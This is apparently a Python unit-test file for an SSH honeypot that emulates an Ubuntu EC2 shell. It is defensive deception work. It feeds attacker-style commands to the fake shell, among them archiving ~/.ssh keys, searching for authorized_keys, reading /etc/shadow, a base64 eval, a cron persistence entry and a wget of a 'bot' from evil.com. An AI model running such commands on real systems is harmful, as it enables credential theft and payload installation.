"""Command families migrated from dataset_cleaned.json (sys_tools and friends).

Each test checks behaviour that a real Ubuntu 22.04 EC2 box shows and that the
golden snapshot alone would not pin down: session state, exit status, pipes,
permissions and agreement between tools.
"""

import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "Honeypot"))

import state_manager as sm  # noqa: E402

HANG = "\x00__HANG__\x00"


class Base(unittest.TestCase):
    def setUp(self):
        sm._log_unknown_command = lambda *a, **k: None
        sm._log_net_request = lambda *a, **k: None
        self.vfs = sm.create_session_vfs()

    def run_cmd(self, cmd):
        return sm.get_response(cmd, username="ubuntu", client_ip="185.234.219.72", client_port=63606, vfs=self.vfs)


class Shell(Base):
    def test_exit_status_drives_and_or(self):
        self.assertEqual(self.run_cmd("stat /nope >/dev/null 2>&1 && echo yes || echo no"), "no")
        self.assertEqual(self.run_cmd("grep -q root /etc/passwd && echo found"), "found")
        self.run_cmd("ls /nope")
        self.assertNotEqual(self.run_cmd("echo $?"), "0")
        self.run_cmd("true")
        self.assertEqual(self.run_cmd("echo $?"), "0")

    def test_command_substitution_and_variables(self):
        self.assertEqual(self.run_cmd("echo $(whoami)"), "ubuntu")
        self.assertEqual(self.run_cmd("x=5; echo $x"), "5")
        self.assertEqual(self.run_cmd("eval $(echo 'ZWNobyBoZWxsbw==' | base64 -d)"), "hello")

    def test_for_loop_ping_sweep_finds_nothing_outside_vpc(self):
        out = self.run_cmd("for i in {1..20}; do ping -c 1 -W 1 192.168.1.$i > /dev/null && echo 192.168.1.$i; done")
        self.assertEqual(out, "")

    def test_for_loop_with_pipe(self):
        self.assertEqual(self.run_cmd("for i in a b c; do echo $i; done | tail -1"), "c")


class WritePermissions(Base):
    """Old VFS commands refuse to write where uid 1000 cannot (issue 1.1)."""

    def test_system_dirs_are_read_only(self):
        self.assertEqual(self.run_cmd("touch /etc/evil"), "touch: cannot touch '/etc/evil': Permission denied")
        self.assertEqual(self.run_cmd("mkdir /usr/x"), "mkdir: cannot create directory '/usr/x': Permission denied")
        self.assertEqual(self.run_cmd("rm /etc/passwd"), "rm: cannot remove '/etc/passwd': Permission denied")
        self.assertEqual(self.run_cmd("cp /etc/hostname /bin/x"),
                         "cp: cannot create regular file '/bin/x': Permission denied")
        self.assertEqual(self.run_cmd("mv /etc/hostname /tmp/"),
                         "mv: cannot move '/etc/hostname' to '/tmp/hostname': Permission denied")
        self.assertIn("root:x:0:0", self.run_cmd("cat /etc/passwd"))

    def test_home_and_tmp_stay_writable(self):
        self.run_cmd("mkdir -p /tmp/a/b; touch ~/f; cp /etc/hostname /tmp/h; mv /tmp/h /tmp/h2")
        self.assertEqual(self.run_cmd("ls /tmp/a ~/f /tmp/h2"), "/home/ubuntu/f  /tmp/h2\n/tmp/a:\nb")
        self.assertEqual(self.run_cmd("rm -r /tmp/a; ls /tmp/a 2>/dev/null; echo $?"), "1")

    def test_sticky_tmp(self):
        # /tmp/.X11-unix belongs to root; /tmp is sticky, so it cannot be removed
        self.assertEqual(self.run_cmd("rm -r /tmp/.X11-unix"),
                         "rm: cannot remove '/tmp/.X11-unix': Operation not permitted")


class Redirections(Base):
    """Old commands honour >, >>, 2>, 2>&1, &> and < (issue 1.2)."""

    def test_stdout_and_stderr(self):
        self.assertEqual(self.run_cmd("ls /nope >/dev/null 2>&1 && echo yes || echo no"), "no")
        self.assertEqual(self.run_cmd("ls /nope 2>/dev/null"), "")
        self.run_cmd("id > /tmp/id; whoami >> /tmp/id")
        self.assertEqual(self.run_cmd("cat /tmp/id").split("\n")[1], "ubuntu")
        self.run_cmd("cat /etc/shadow 2>/tmp/err")
        self.assertEqual(self.run_cmd("cat /tmp/err"), "cat: /etc/shadow: Permission denied")

    def test_target_errors_skip_the_command(self):
        self.assertEqual(self.run_cmd("echo hi > /etc/test"), "-bash: /etc/test: Permission denied")
        self.assertEqual(self.run_cmd("ls > /tmp"), "-bash: /tmp: Is a directory")
        self.assertEqual(self.run_cmd("cat < /nope"), "-bash: /nope: No such file or directory")

    def test_quoted_and_unspaced(self):
        self.assertEqual(self.run_cmd("echo '>' quoted"), "> quoted")
        self.run_cmd("echo x>/tmp/a")
        self.assertEqual(self.run_cmd("cat < /tmp/a"), "x")

    def test_fallback_errors_are_stderr(self):
        self.assertEqual(self.run_cmd("iptables -L 2>/dev/null"), "")


class TextFilters(Base):
    def test_awk_on_passwd(self):
        self.assertEqual(self.run_cmd("awk -F: '$3 == 0 {print $1}' /etc/passwd"), "root")  # [real]
        self.assertEqual(self.run_cmd("awk -F: '$3 >= 1000 {print $1}' /etc/passwd"), "nobody\nubuntu")  # [real]

    def test_awk_quote_error_matches_gawk(self):
        self.assertEqual(self.run_cmd("awk \\'{print}\\' test.txt"),
                         "awk: cmd. line:1: '{print}'\nawk: cmd. line:1: ^ invalid char ''' in expression")  # [real]

    def test_pipeline_filters(self):
        self.assertEqual(self.run_cmd("cut -d: -f1 /etc/passwd | sort | head -2"), "_apt\n_chrony")  # chronyd (2026-11-11)
        self.assertEqual(self.run_cmd("echo hello | tr a-z A-Z"), "HELLO")
        self.assertEqual(self.run_cmd("echo aGk= | base64 -d"), "hi")

    def test_sed_in_place_needs_write_permission(self):
        self.assertIn("couldn't open temporary file /etc/sed", self.run_cmd("sed -i 's/a/b/' /etc/passwd"))
        self.run_cmd("echo hello > /tmp/s.txt")
        self.run_cmd("sed -i 's/hello/bye/' /tmp/s.txt")
        self.assertEqual(self.run_cmd("cat /tmp/s.txt"), "bye")

    def test_filters_wait_on_terminal_without_input(self):
        self.assertTrue(self.run_cmd("awk '{print}'").endswith(HANG))


class Files(Base):
    def test_find_root_lists_vfs_and_permission_errors(self):
        out = self.run_cmd("find / -name authorized_keys")
        self.assertIn("/home/ubuntu/.ssh/authorized_keys", out)
        self.assertIn("find: '/root': Permission denied", out)
        self.assertEqual(self.run_cmd("find / -name authorized_keys 2>/dev/null"),
                         "/home/ubuntu/.ssh/authorized_keys")  # [real]

    def test_find_sees_session_files(self):
        self.run_cmd("touch /tmp/dropper.sh")
        # the 0700 systemd-private dirs are unreadable for ubuntu, as on a real box
        self.assertEqual(self.run_cmd("find /tmp -name 'dropper*' 2>/dev/null"), "/tmp/dropper.sh")
        self.assertEqual(self.run_cmd("find / -name"), "find: missing argument to `-name'")  # [real]

    def test_stat_file_hashes(self):
        self.assertEqual(self.run_cmd("stat /fakefile"), "stat: cannot statx '/fakefile': No such file or directory")
        self.assertEqual(self.run_cmd("file /sbin/init"), "/sbin/init: symbolic link to /lib/systemd/systemd")
        md5 = self.run_cmd("md5sum /etc/passwd").split()[0]
        self.assertEqual(self.run_cmd("cat /etc/passwd | md5sum").split()[0], md5)


class Archives(Base):
    def test_tar_round_trip(self):
        err = self.run_cmd("tar -czf /tmp/k.tgz /home/ubuntu/.ssh")
        self.assertEqual(err, "tar: Removing leading `/' from member names")  # [real]
        self.run_cmd("mkdir /tmp/out")
        self.run_cmd("tar -xzf /tmp/k.tgz -C /tmp/out")
        self.assertIn("id_rsa", self.run_cmd("ls /tmp/out/home/ubuntu/.ssh"))

    def test_tar_errors_are_real(self):
        self.assertIn("tar: /root: Cannot open: Permission denied", self.run_cmd("tar -czf /tmp/r.tgz /root"))
        self.run_cmd("touch empty")
        self.assertEqual(self.run_cmd("tar -xzf empty"), "\ngzip: stdin: unexpected end of file\n"
                         "tar: Child returned status 1\ntar: Error is not recoverable: exiting now")  # [real]

    def test_gzip_and_zip(self):
        self.run_cmd("echo data > /tmp/g.txt")
        self.run_cmd("gzip /tmp/g.txt")
        self.assertEqual(self.run_cmd("ls /tmp/g.txt*"), "/tmp/g.txt.gz")
        self.assertEqual(self.run_cmd("zcat /tmp/g.txt.gz"), "data")
        self.assertIn("adding: .ssh/id_rsa", self.run_cmd("zip -r /tmp/s.zip .ssh"))
        self.assertIn("inflating: /tmp/u/.ssh/id_rsa", self.run_cmd("unzip -o /tmp/s.zip -d /tmp/u"))


class SystemInfo(Base):
    def test_network_views_agree(self):
        self.assertIn("ens5", self.run_cmd("ip -br a"))
        self.assertIn("06:60:68:67:27:c7", self.run_cmd("arp -a"))
        self.assertIn("172.31.32.1", self.run_cmd("route -n"))
        self.assertIn("6.8.0-1046-aws", self.run_cmd("sysctl kernel.osrelease"))
        self.assertEqual(self.run_cmd("uname -r"), self.run_cmd("sysctl -n kernel.osrelease"))

    def test_real_strings(self):
        self.assertEqual(self.run_cmd("mount | grep cgroup"), "cgroup2 on /sys/fs/cgroup type cgroup2 "
                         "(rw,nosuid,nodev,noexec,relatime,nsdelegate,memory_recursiveprot)")  # [real]
        self.assertEqual(self.run_cmd("chage -l root"), "chage: Permission denied.")  # [real]
        self.assertEqual(self.run_cmd("crontab -u root -l"), "must be privileged to use -u")  # [real]
        self.assertEqual(self.run_cmd("systemd-detect-virt"), "amazon")  # [real]

    def test_crontab_persists_in_session(self):
        self.run_cmd("echo '* * * * * /tmp/x' > /tmp/c")
        self.run_cmd("crontab /tmp/c")
        self.assertEqual(self.run_cmd("crontab -l"), "* * * * * /tmp/x")

    def test_which_respects_absent_binaries(self):
        self.assertEqual(self.run_cmd("which php"), "")
        self.assertEqual(self.run_cmd("which ls"), "/usr/bin/ls")  # [real]


class Network(Base):
    def test_dns_and_ping_agree(self):
        self.assertIn("104.18.26.120", self.run_cmd("host example.com"))
        self.assertIn("(104.18.26.120)", self.run_cmd("ping -c 1 example.com"))
        self.assertIn("104.18.26.120", self.run_cmd("curl -v http://example.com 2>&1"))

    def test_ssh_and_scp_real_strings(self):
        self.assertEqual(self.run_cmd("ssh root@localhost"), "Host key verification failed.")  # [real]
        self.assertEqual(self.run_cmd("scp a root@127.0.0.1:/tmp/"),
                         "Host key verification failed.\nlost connection")  # [real]
        self.assertTrue(self.run_cmd("ssh root@8.8.8.8").endswith(HANG))

    def test_wget_stdout(self):
        self.assertEqual(self.run_cmd("wget -q -O - checkip.amazonaws.com"), sm._PERSONA_PUBLIC_IP)  # [real]


class OldCommandFixes(Base):
    """Issues 1.3-1.8 in PERSONA_ISSUES.md."""

    def test_history_pipes(self):
        self.assertEqual(len(self.run_cmd("history | tail -3").splitlines()), 3)
        self.assertEqual(self.run_cmd("history | head -1"), self.run_cmd("history").splitlines()[0])

    def test_date_any_format(self):
        self.assertEqual(self.run_cmd("date +%Z"), "EET")
        self.assertRegex(self.run_cmd("date"), r"^\w{3} \w{3} [ \d]\d \d\d:\d\d:\d\d EET \d{4}$")
        self.assertEqual(self.run_cmd("date -d @0 -u +%F"), "1970-01-01")
        self.assertEqual(self.run_cmd("date -d garbage"), "date: invalid date ‘garbage’")
        self.assertIn("Time zone:", self.run_cmd("timedatectl"))

    def test_ps_e_format(self):
        lines = self.run_cmd("ps -e").splitlines()
        self.assertEqual(lines[0], "    PID TTY          TIME CMD")
        self.assertEqual(lines[1].split()[-1], "systemd")

    def test_curl_in_pipelines(self):
        self.assertEqual(self.run_cmd("curl -s ifconfig.me | wc -c"), str(len(sm._PERSONA_PUBLIC_IP) + 1))
        self.assertEqual(self.run_cmd("curl -v http://example.com 2>&1 | head -1"), "*   Trying 104.18.26.120:80...")

    def test_wget_agrees_with_curl(self):
        out = self.run_cmd("wget http://example.com/x.sh")
        self.assertIn("Length: 0 [application/octet-stream]", out)
        self.assertIn("‘x.sh’ saved [0/0]", out)
        self.assertIn("Cannot write to ‘/etc/bot’", self.run_cmd("wget -q http://evil.com/bot -O /etc/bot"))
        self.assertIn("failed: Connection refused.", self.run_cmd("wget http://127.0.0.1/x"))


if __name__ == "__main__":
    unittest.main()
